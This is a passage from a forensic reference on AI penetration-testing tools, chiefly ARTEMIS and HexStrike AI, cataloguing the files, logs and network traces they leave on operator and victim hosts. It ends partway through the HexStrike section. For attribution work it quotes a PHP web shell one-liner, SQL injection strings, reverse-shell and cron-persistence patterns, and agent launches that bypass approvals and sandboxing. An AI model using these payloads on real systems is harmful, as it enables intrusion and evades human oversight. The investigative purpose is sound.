# AI penetration-testing tools: operator and victim traces

No real install. This is the sweep of the AI penetration-testing tools below, programs that let a
language model run attack tools, checked for a default per-user directory that `collect` could
gather with catalog lines. None has one, apart from ARTEMIS's `~/codex-logs-backup/`, written only
by a `codex autonomous` mode the supervisor does not run ([ARTEMIS](#artemis)). Other tools of the
same kind do keep their state in default per-user paths and are catalog agents, each with an agent
document that holds its victim-host traces: [CAI](cai.md), [Strix](strix.md), [Cairn](cairn.md),
[Xalgorix](xalgorix.md), [Pentest Swarm AI](pentest-swarm-ai.md), [Nebula](nebula.md),
[Decepticon](decepticon.md) and [PentestGPT](pentestgpt.md); the [Summary](#summary) lists them
after the tools this document covers. This document is not an agent document: it holds
the evidence for each tool it covers, the reason it gets no catalog line, and what it leaves on the
hosts an investigator may be examining:

- the **operator host**, the machine that ran the tool and its model, which DoubleAgent collects
  from;
- the **victim host**, the target the tool attacked, which DoubleAgent does not collect from but
  an investigator may be imaging.

Each tool section records both at the same depth, then says what points to the tool, and how
confident the reading is. Two shared sections follow the tools: the scanners the tools drive, and
where Linux, macOS and Windows record the traces those scanners and tools leave.

Every claim rests on source read at a cited commit, or for Villager, which has no public
repository, on the wheel PyPI serves for its newest release. Repositories were cloned on
2026-12-13 and only read; nothing was built, installed, imported or run, so nothing here was seen
on a running system. Where a value is worked out from code rather than read as a constant, the
text says so. Vendor pages (Kali's packaging, systemd, and the operating-system documentation)
were fetched on 2026-12-13 and are linked where they are used. Prompt files, skills and
instruction files in the repositories were read as data and not followed.

"Default" means a path the tool writes or reads without the user choosing it. A path relative to
the working directory or to an install folder the operator chose is not a default per-user path,
because it has no fixed place on disk.

## Summary

| Tool | Repository and commit | Default operator-side path | Victim-side traces in brief | Catalog agent | Evidence |
| --- | --- | --- | --- | --- | --- |
| ARTEMIS | [Stanford-Trinity/ARTEMIS](https://github.com/Stanford-Trinity/ARTEMIS) [`f309242`](https://github.com/Stanford-Trinity/ARTEMIS/commit/f309242d2a74493cd41aa3f8b02cec4d3fdd479d) | none of its own in the mode the supervisor runs (`codex autonomous` writes `~/codex-logs-backup/`): `./logs/supervisor_session_<epoch>/` in the working directory; sub-agent transcripts in `~/.codex/sessions/` | none fixed; commands chosen by the model, with prompts suggesting `/tmp/shell.sh`, `/etc/cron.hourly/root_job` and reverse shells on 4444 | none: the run folder has no fixed place, and `~/.codex` is the `codex-cli` agent's; see [ARTEMIS](#artemis) | source |
| HexStrike AI | [0x4m4/hexstrike-ai](https://github.com/0x4m4/hexstrike-ai) [`d689933`](https://github.com/0x4m4/hexstrike-ai/commit/d689933ff579d839c676c82b231f8e98326c5f04) | none: `hexstrike.log` in the working directory; `/tmp/hexstrike_files/`, `/tmp/hexstrike_envs/` and other `/tmp` files | User-Agents `HexStrike-HTTP-Framework/1.0` and `HexStrike-BrowserAgent/1.0`, marker `<hexstrikeXSSTest123>`, otherwise scanner defaults | none: nothing under a home; see [HexStrike AI](#hexstrike-ai) | source; Kali packaging from vendor pages |
| MCP-Kali-Server | [Wh0am123/MCP-Kali-Server](https://github.com/Wh0am123/MCP-Kali-Server) [`00154c0`](https://github.com/Wh0am123/MCP-Kali-Server/commit/00154c053845b2ec4c3eef49ad09dd9bb2d3b7aa) | none: logs to the standard streams; `/tmp/mks_msf_resource.rc` while Metasploit runs; Kali: `/usr/share/mcp-kali-server/`, `/etc/default/` | scanner defaults only | none: no store; see [MCP-Kali-Server](#mcp-kali-server) | source; Kali packaging from vendor pages |
| Villager | no public repository; [PyPI `villager` 0.2.1rc1](https://pypi.org/project/villager/0.2.1rc1/) wheel, sha256 `c440177657b7c817c94b1d583e7e9bba1816bf56755313cf0903174651608790` | none: `dataset_output/` and `<task id>.mermaid` in the working directory | not determined: the code that reaches a target is not in the wheel | none: everything is relative to the working directory; see [Villager](#villager) | shipped package |
| CyberStrikeAI | [Sycun/CyberStrikeAI](https://github.com/Sycun/CyberStrikeAI) [`af6cf75`](https://github.com/Sycun/CyberStrikeAI/commit/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836) (re-upload of the deleted original) | none: all state in the install folder (`data/conversations.db`, `data/pi-sessions/`, `tmp/c2/`); `~/.cyberstrike/venvs/<name>` holds only Python packages | its own implant: `X-Implant-Token` and `X-Session-Token` headers, `/tmp/.cs_ss.png`, `SystemUpdate` Run value and task, `com.apple.systemupdate.plist`; web shell User-Agent `CyberStrikeAI-WebShell/1.0` | none: the install folder has no fixed place; see [CyberStrikeAI](#cyberstrikeai) | source |
| CAI | [aliasrobotics/cai](https://github.com/aliasrobotics/cai) [`6dc7925`](https://github.com/aliasrobotics/cai/commit/6dc79257777f5f1c9500b4d2319935d34a47412e) | `~/.cai/` (transcripts in `logs/cai_*.jsonl`), `~/.cai_unattributed.log` and, on Linux, the continuous-ops unit `~/.config/systemd/user/cai-cops-*.service`; releases up to 0.5.10 write transcripts to `./logs/` | none fixed: commands chosen by the model, run on a target only over SSH or a shell the model opened; `execute_code` files named `exploit.<ext>` by default; `fetch_url`'s Chrome 124 User-Agent | `cai`; see [cai.md](cai.md#victim-host) | source |
| Strix | [usestrix/strix](https://github.com/usestrix/strix) [`6fd105f`](https://github.com/usestrix/strix/commit/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053) | `~/.strix/`; one run folder per scan in `strix_runs/` under the start folder | none fixed; browser User-Agent Chrome 131, Chrome 125 on a proxy replay with none; clients that honor the proxy variables pass a Caido proxy in the sandbox container, while raw-socket scanners and requests to `localhost` do not | `strix`; see [strix.md](strix.md#victim-host) | source |
| Cairn | [oritera/Cairn](https://github.com/oritera/Cairn) [`8e7e0ea`](https://github.com/oritera/Cairn/commit/8e7e0ea67552383851dfcabfba0c4e9c8d007878) | `~/.local/share/cairn/cairn.db` on Linux and macOS (`<clone>/datas/cairn/` under Compose); the coding agents it runs keep their own state | none of its own: the coding agents choose every command, from a Kali worker container with host networking | `cairn`; see [cairn.md](cairn.md#victim-host) | source |
| Xalgorix | [xalgorix/xalgorix](https://github.com/xalgorix/xalgorix) [`69b2b01`](https://github.com/xalgorix/xalgorix/commit/69b2b01df835e4debc9559499ff58d18158924dd) | `~/.xalgorix/`, `~/.xalgorix.env`, `~/xalgorix-data/` of earlier builds; the Docker volume `xalgorix-data` | HTTP tools' User-Agent Chrome 120 on Windows; marker `XALG0R1XTEST`; callbacks to a public interactsh server; on the operator host, `/etc/systemd/system/xalgorix.service` | `xalgorix`; see [xalgorix.md](xalgorix.md#victim-host) | source |
| Pentest Swarm AI | [Armur-Ai/Pentest-Swarm-AI](https://github.com/Armur-Ai/Pentest-Swarm-AI) [`f21dce5`](https://github.com/Armur-Ai/Pentest-Swarm-AI/commit/f21dce59403738fa06cfe1107f5bfb39c9a9cbd3) | `~/.pentestswarm/` and `pentestswarm` in the configuration folder; each scan's `audit.jsonl` in `./reports` | the swarm runner's Chrome 141 macOS User-Agent; host `evil.pentestswarm.invalid` in its probes; on a crAPI target, an account `atk_<nonce>@example.com` | `pentest-swarm-ai`; see [pentest-swarm-ai.md](pentest-swarm-ai.md#victim-host) | source |
| Nebula | [berylliumsec/nebula](https://github.com/berylliumsec/nebula) [`822cc8e`](https://github.com/berylliumsec/nebula/commit/822cc8e3dd0d541528b9fbf60c2c91ba985a113e) | `~/.local/share/nebula/v3/` (standalone Core), `io.nebula.security/core/` in the desktop app's data folder, `~/.config/nebula/chat.json`; the Docker volume `nebula-data` | none fixed: the model writes each command, run from a Kali container whose `nmap` is unprivileged (connect scans, by inference) and whose traffic leaves through the project's scope filter or a VPN; on SSH hosts it registers, the memory runner's state under `/var/lib/nebula-memory-runner/` | `nebula`; see [nebula.md](nebula.md#victim-host) | source |
| Decepticon | [BitterSecurity/Decepticon](https://github.com/BitterSecurity/Decepticon) [`76849b1`](https://github.com/BitterSecurity/Decepticon/commit/76849b10439139fd3e04c2dfab62aacfedc9da08) | `~/.decepticon/`, `~/decepticon-workspace-backup/`, the operations daemon's systemd unit or launch agent; the Compose volumes `decepticon_langgraph_data`, `decepticon_postgres_data` and `decepticon_neo4j_data` | none fixed: the model writes each command, run in a Kali sandbox container with pinned recon tools (subfinder, httpx, katana, nuclei, naabu, gobuster) and an interactsh client at its own default server | `decepticon`; see [decepticon.md](decepticon.md#victim-host) | source |
| PentestGPT | [GreyDGL/PentestGPT](https://github.com/GreyDGL/PentestGPT) [`e8b1bb7`](https://github.com/GreyDGL/PentestGPT/commit/e8b1bb77d1ac00329675cec3b060aba971ec1ac8), `v1.0.0` at [`83ae364`](https://github.com/GreyDGL/PentestGPT/commit/83ae3647603de8c66229f0877faef77a53f5c8f6) | `~/.pentestgpt/` (v1.0.0); the Claude Code or Codex state it drives, in the home or in the Docker volumes `pentestgpt_claude-config`, `pentestgpt-claude`, `pentestgpt-codex` and `pentestgpt_ccr-config`; run folders in the working directory | none of its own: Claude Code or Codex runs every command, with permission checks off; the v1.0.0 prompt names scanners, reverse-shell ports and privilege-escalation checks | `pentestgpt`; see [pentestgpt.md](pentestgpt.md#victim-host) | source |

## ARTEMIS

[Stanford-Trinity/ARTEMIS](https://github.com/Stanford-Trinity/ARTEMIS) at
[`f309242d2a74493cd41aa3f8b02cec4d3fdd479d`](https://github.com/Stanford-Trinity/ARTEMIS/commit/f309242d2a74493cd41aa3f8b02cec4d3fdd479d)
(2025-12-31, no tag). ARTEMIS is a Python supervisor that starts sub-agents built from a modified
copy of the Codex command line, vendored in `codex-rs/`. The supervisor plans; each sub-agent is a
`codex exec` process whose model runs shell commands. No part of ARTEMIS is installed on a target.

### Operator host

#### The supervisor's run folder

Each run makes `./logs/supervisor_session_<UTC epoch seconds>/` under the folder the supervisor was
started in, unless `--resume-dir` names an existing one
([supervisor.py:80-90](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/supervisor/supervisor.py#L80-L90)).
It holds:

- `supervisor.log`
  ([supervisor.py:22](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/supervisor/supervisor.py#L22)),
  `supervisor_todo.json` and `supervisor_notes/`
  ([tools.py:23-25](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/supervisor/tools.py#L23-L25));
- `supervisor_heartbeat.json`, `session_metadata.json` (the whole task configuration, targets and
  scope included) and one `supervisor_iteration_NNN.json` per planning round
  ([orchestrator.py:102](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/supervisor/orchestration/orchestrator.py#L102),
  [orchestrator.py:453-455](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/supervisor/orchestration/orchestrator.py#L453-L455),
  [orchestrator.py:495](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/supervisor/orchestration/orchestrator.py#L495));
- `vulnerabilities_found.log`
  ([orchestrator.py:306](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/supervisor/orchestration/orchestrator.py#L306));
- `workspaces/<instance id>/`, one per sub-agent, holding `realtime_context.txt`,
  `final_result.json`, `status.json` and `followup_input.json`
  ([realtime_logger.rs:39](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/codex-rs/exec/src/realtime_logger.rs#L39),
  [realtime_logger.rs:496](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/codex-rs/exec/src/realtime_logger.rs#L496),
  [exec lib.rs:498-499](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/codex-rs/exec/src/lib.rs#L498-L499)),
  and `custom_prompt_<instance id>.md` when the supervisor wrote a custom prompt, which the code
  does not remove
  ([instance_manager.py:44-56](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/supervisor/orchestration/instance_manager.py#L44-L56));
- `triage_instances/triager_<id>/`, one per triage agent, holding `triage_conversation.log` and
  `conversation_history.json`
  ([triage_manager.py:55-56](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/supervisor/triage/triage_manager.py#L55-L56),
  [triage_manager.py:378](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/supervisor/triage/triage_manager.py#L378)),
  and `triage_instances/session_vulnerabilities.jsonl`
  ([vulnerability_storage.py:19](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/supervisor/vulnerability_storage.py#L19)).

#### The sub-agents' Codex state

Each sub-agent is a Codex build, so it keeps Codex's state under `$CODEX_HOME`, or `~/.codex` when
the variable is unset or empty
([config.rs:861-886](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/codex-rs/core/src/config.rs#L861-L886)).
Every sub-agent session writes one transcript,
`sessions/YYYY/MM/DD/rollout-<date>-<session id>.jsonl`
([rollout.rs:260-292](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/codex-rs/core/src/rollout.rs#L260-L292)).
That transcript holds every shell command the model ran, with its arguments. It is the early Codex
shape, a flat stream of items with no event envelope
([rollout.rs:124-140](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/codex-rs/core/src/rollout.rs#L124-L140)),
not the record schema in [codex-cli.md](codex-cli.md#record-schema); whether that parser reads it
was not checked.

The supervisor passes each sub-agent `--log-session-dir <workspace>`. The fork uses that folder only
for the real-time log and the status files listed above
([exec lib.rs:228-236](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/codex-rs/exec/src/lib.rs#L228-L236));
the rollout transcript still goes under the Codex home.

`codex autonomous`, a mode the supervisor does not use, writes
`~/codex-logs-backup/autonomous_session_<epoch>/` with `iteration_NNN.json`, `latest.json`,
`session_info.json` and `heartbeat.json`
([main.rs:486-510](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/codex-rs/cli/src/main.rs#L486-L510)).

#### Launch, containers and temporary files

- Each sub-agent starts as a child of the Python supervisor with a copy of its environment:

  ```text
  codex exec --dangerously-bypass-approvals-and-sandbox --skip-git-repo-check
    --log-session-dir <workspace> --instance-id <id> --wait-for-followup -C <workspace>
    --mode <specialist> <task>
  ```

  ([instance_manager.py:77-114](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/supervisor/orchestration/instance_manager.py#L77-L114)).
  The whole command line is in the operator host's process records (see
  [Process creation](#process-creation)).

- `run_docker.sh` runs `docker run -it --env-file .env` with no `--rm` and no `--name`, bind-mounts
  `$(pwd)/logs` into the container and, in OpenRouter mode, `~/.codex/config.toml` read-only
  ([run_docker.sh:23-38](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/run_docker.sh#L23-L38)).
  The run folder therefore lands in the operator's `./logs`. The rollout transcripts go to
  `/root/.codex/sessions/` inside the container's writable layer, which stays on disk until the
  stopped container is removed (inference: `CODEX_HOME` is set nowhere in the repository).
- The Codex binary puts `apply_patch` and `applypatch` links in a `<tmp>/tmp<random>/` folder at
  startup and removes it when it ends normally; a killed process leaves it
  ([arg0 lib.rs:140-200](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/codex-rs/arg0/src/lib.rs#L140-L200)).
  The interactive client keeps pasted images as `<tmp>/codex-clipboard-*.png`
  ([clipboard_paste.rs:91-100](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/codex-rs/tui/src/clipboard_paste.rs#L91-L100)).
- Submissions are posted to a Slack webhook with `curl`
  ([vulnerability.py:72-74](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/supervisor/submissions/vulnerability.py#L72-L74)),
  so the operator host's DNS and outbound connection records show the webhook host.
- No service, cron entry or launch agent is created; a search of the tree for `crontab`,
  `systemctl`, `launchd` and `schtasks` finds only prompt text.

#### Relocation

| Method | Name | Moves | Replaces | Source |
| --- | --- | --- | --- | --- |
| Environment variable | `CODEX_HOME` | the sub-agents' Codex state (`config.toml`, `auth.json`, `sessions/`); a non-empty value must name an existing folder; sub-agents inherit it from the supervisor | `~/.codex` | [config.rs:861-886](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/codex-rs/core/src/config.rs#L861-L886), [instance_manager.py:88](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/supervisor/orchestration/instance_manager.py#L88) |
| Generic base variable | `HOME` (Linux, macOS) | the home that `dirs::home_dir` returns, which the [dirs 6.0.0 page](https://docs.rs/dirs/6.0.0/dirs/fn.home_dir.html) (fetched 2026-12-13) says comes from `$HOME` when it is set and not empty | the account's home | [config.rs:878](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/codex-rs/core/src/config.rs#L878), [core Cargo.toml:24](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/codex-rs/core/Cargo.toml#L24) |
| Platform call (Windows) | user profile known folder | the home on Windows, which the same page says comes from `SHGetKnownFolderPath`; no variable | the profile folder | [config.rs:878](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/codex-rs/core/src/config.rs#L878) |
| Command-line flag | `--resume-dir PATH` | the supervisor's run folder (an existing one is reused) | `./logs/supervisor_session_<epoch>` | [supervisor.py:59](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/supervisor/supervisor.py#L59), [supervisor.py:80-89](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/supervisor/supervisor.py#L80-L89) |
| Command-line flag | `--codex-binary PATH` | which Codex executable runs the sub-agents | `./codex-rs/target/release/codex` | [supervisor.py:63](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/supervisor/supervisor.py#L63) |
| Command-line flag (set by the supervisor) | `--log-session-dir DIR`, `-C DIR` | each sub-agent's real-time log, status files and working folder; not its rollout transcript | the Codex home | [instance_manager.py:77-87](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/supervisor/orchestration/instance_manager.py#L77-L87), [exec lib.rs:228-236](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/codex-rs/exec/src/lib.rs#L228-L236) |
| Working directory | `./logs/` | the run folder follows the folder the supervisor was started in | none | [supervisor.py:88](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/supervisor/supervisor.py#L88) |
| Docker bind mounts | `$(pwd)/logs`, `~/.codex/config.toml` | the run folder out of the container; the host's Codex settings into it | none | [run_docker.sh:25-38](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/run_docker.sh#L25-L38) |

The `.env` file the supervisor loads holds model and key settings only; none names a folder
([supervisor.py:13-14](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/supervisor/supervisor.py#L13-L14)).

### Victim host

#### What reaches a target

Nothing in the source is a fixed value a target sees: no HTTP client, User-Agent, header, probe
path, payload file or callback service. Everything that reaches a target is a shell command a
sub-agent's model chose, run from the operator's jump host or container with no approval step and
no sandbox
([instance_manager.py:80](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/supervisor/orchestration/instance_manager.py#L80)).
The target sees the jump host's address. The sub-agents' own User-Agent,
`codex_cli_rs/<version> (...)`, goes to the model provider, not to a target
([user_agent.rs:1-16](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/codex-rs/core/src/user_agent.rs#L1-L16)).

Fixed limits that shape what a target logs:

- Each shell command is killed after 10 seconds unless the model passes a longer `timeout_ms`
  ([exec.rs:31](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/codex-rs/core/src/exec.rs#L31)),
  so a long scan shows either as one command with a longer limit or as repeated short runs.
- Each sub-agent runs for 60 minutes unless the supervisor's model asks otherwise
  ([tools.py:488](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/supervisor/tools.py#L488)).
- A triage agent re-checks each reported finding with its own `bash` tool (60-second limit) and may
  start one more sub-agent
  ([triage_tools.py:726-742](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/supervisor/triage/triage_tools.py#L726-L742),
  [triage_tools.py:370-371](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/supervisor/triage/triage_tools.py#L370-L371)),
  so a finding is usually exercised a second time, from the same address, later in the run.

#### Commands the role prompts suggest

A router picks one of nine role prompts for each task
([exec lib.rs:38-57](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/codex-rs/exec/src/lib.rs#L38-L57)).
The prompts are bundled into the binary and hold example command lines; a model may copy or change
them. Each row is a suggestion, not a fixed value.

| Role prompt | Suggested commands | Source |
| --- | --- | --- |
| enumeration | `nmap -sn <range> --max-retries 1 -T3 --min-rate 100`; `nmap -sS -p- -T4 --max-retries 2 --min-rate 100 -Pn <host>`; `nmap -sV -sC`; `masscan --rate 1000`; `whatweb`; `nikto -host <url> -maxtime 600 -Tuning 1,2,3`; `nuclei -u <url> -severity high,critical`; `amass`, `subfinder`; `sqlmap --timeout=10 --retries=1 --batch` | [enumeration.md:9-35](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/codex-rs/core/enumeration.md#L9-L35), [enumeration.md:60-95](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/codex-rs/core/enumeration.md#L60-L95) |
| web enumeration | `gobuster dir` with `directory-list-2.3-medium.txt`, `-t 25` and `-s "200,204,301,302,307,401"`; `ffuf -t 50 -mc 200,204,301,302,307,401 -to 10`; `nikto -Display V -o nikto_report.txt`; a ZAP baseline scan; `hakrawler` | [web_enumeration.md:13-38](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/codex-rs/core/web_enumeration.md#L13-L38), [web_enumeration.md:47-63](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/codex-rs/core/web_enumeration.md#L47-L63) |
| web | `sqlmap --batch --level=2 --risk=2 --dump`; `1' OR '1'='1`, `1' AND sleep(5)--`; a NoSQL `$ne` login body | [web.md:9-23](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/codex-rs/core/web.md#L9-L23) |
| shelling | reverse shells over `/dev/tcp`, Python, PHP, `nc`, `ncat --ssl` and `socat`, tried on ports 4444, then 5555, 80 and 443; the PHP web shell `<?php system($_GET['cmd']); ?>`; a script written to `/tmp/shell.sh` and added to `cron.hourly` | [shelling.md:5-34](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/codex-rs/core/shelling.md#L5-L34) |
| Linux privilege escalation | a reverse shell written to `/etc/cron.hourly/root_job`; `linpeas.sh` fetched with `wget` as a last resort | [linux_privesc.md:139-158](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/codex-rs/core/linux_privesc.md#L139-L158) |
| Windows privilege escalation, Active Directory | a reverse-shell script "in a folder where Tasks run", run with `schtasks /run`; `GetNPUsers.py`, `winPEAS.bat`; anonymous `ldapsearch`, `smbclient -L`, `rpcclient` | [windows_privesc.md:10-33](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/codex-rs/core/windows_privesc.md#L10-L33), [active_directory.md:14-50](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/codex-rs/core/active_directory.md#L14-L50) |

The scanners these lines name leave their own traces; see
[Scanners the agents drive](#scanners-the-agents-drive).

#### Files, callbacks and cleanup on a target

- Files: none fixed. The prompts suggest `/tmp/shell.sh`, `/etc/cron.hourly/root_job`,
  `linpeas.sh` in the shell's working folder, and a PHP web shell with no fixed name. A cron file is
  a persistence entry ([Persistence locations](#persistence-locations)); a `sudo` run is written to
  the authentication log ([Authentication logs](#authentication-logs)).
- Callbacks: the sample configuration tells the agent to self-host any out-of-band service and names
  a helper script on the jump host for a private Interactsh or Burp Collaborator server
  ([example.yaml:37-39](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/configs/stanford/example.yaml#L37-L39)).
  That is one sample file, not code; ARTEMIS fixes no public callback server.
- History: no prompt tells the model to suppress shell history; commands typed in an interactive
  shell on the target go to that shell's history file ([Shells](#shells)).
- Cleanup: nothing removes what a model dropped. The Slack report tool has a required `cleanup`
  field, "Cleanup instructions"
  ([main.rs:1712-1715](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/codex-rs/cli/src/main.rs#L1712-L1715)):
  the model describes how to undo its changes, and nothing performs them.

### Attribution

On a target, nothing in the source names ARTEMIS. The prompt lines above are the nearest thing and
are weak: the status lists `200,204,301,302,307,401`, `nikto -maxtime 600 -Tuning 1,2,3`, and
`sqlmap --batch --level=2 --risk=2 --dump` come from these prompts, but cheat sheets carry the same
lines. Signs of an automated agent, without naming it (inference): commands that stop at 10 seconds
and are re-run with a longer limit; the same scanner run against many hosts by several sub-agents
at once; reverse-shell attempts on 4444, 5555, 80 and 443 in that order; and a second pass at each
finding from the same address minutes later. On the operator host, the run folder and the rollout
transcripts name the tool and hold every command.

### Confidence

High for the operator-host paths, which are fixed in source. The victim side is low by nature:
every command is a model's choice. Not determined: how many sub-agents run at once (no fixed count
in `supervisor/config.py` or `tools.py`); which tools the operator's image holds, since the
repository's `Dockerfile` installs only build tools and `curl`
([Dockerfile:1-11](https://github.com/Stanford-Trinity/ARTEMIS/blob/f309242d2a74493cd41aa3f8b02cec4d3fdd479d/Dockerfile#L1-L11));
and where Docker keeps a container's own log file.

**No catalog line:** the run folder is relative to the working directory, which has no fixed place.
The sub-agents' transcripts sit under `~/.codex`, the folder the `codex-cli` catalog agent
gathers ([codex-cli.md](codex-cli.md)); a separate ARTEMIS line would collect the same files twice.
`~/codex-logs-backup/` belongs to a mode the supervisor does not run, so it gets no line either.

## HexStrike AI

[0x4m4/hexstrike-ai](https://github.com/0x4m4/hexstrike-ai) at
[`d689933ff579d839c676c82b231f8e98326c5f04`](https://github.com/0x4m4/hexstrike-ai/commit/d689933ff579d839c676c82b231f8e98326c5f04)
(2026-08-03, no tag). HexStrike AI is a Flask server, `hexstrike_server.py` (17,289 lines), that
runs security tools for an AI client on the server's own host, and an MCP client,
`hexstrike_mcp.py`, that any MCP-capable agent loads. (MCP, the Model Context Protocol, is the
standard way an AI agent calls an outside tool.) The server builds one command string per call and
runs it through a shell
([hexstrike_server.py:5272-5279](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L5272-L5279)).
The file is too large to have been read line by line; a template in a part not listed here is not
excluded.

### Operator host

#### Log and scratch folders

- `hexstrike.log`, opened in append mode in the folder the server was started in, beside the
  console log; without write permission the server logs to the console only
  ([hexstrike_server.py:74-90](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L74-L90)).
  Each command gets a line `EXECUTING: <command>`
  ([hexstrike_server.py:6872](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L6872)),
  so the log holds every command the AI sent.
- `/tmp/hexstrike_envs/<env name>`, Python virtual environments for scripts, never removed
  ([hexstrike_server.py:5708](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L5708)),
  and `/tmp/hexstrike_files/`, the file API's folder
  ([hexstrike_server.py:8931](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L8931)).
  Every script sent to `/api/python/execute` is written there as `script_<unix time>.py` and
  deleted after its run; other files stay
  ([hexstrike_server.py:14498-14527](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L14498-L14527)).
- The MCP client keeps no files; it logs to stderr
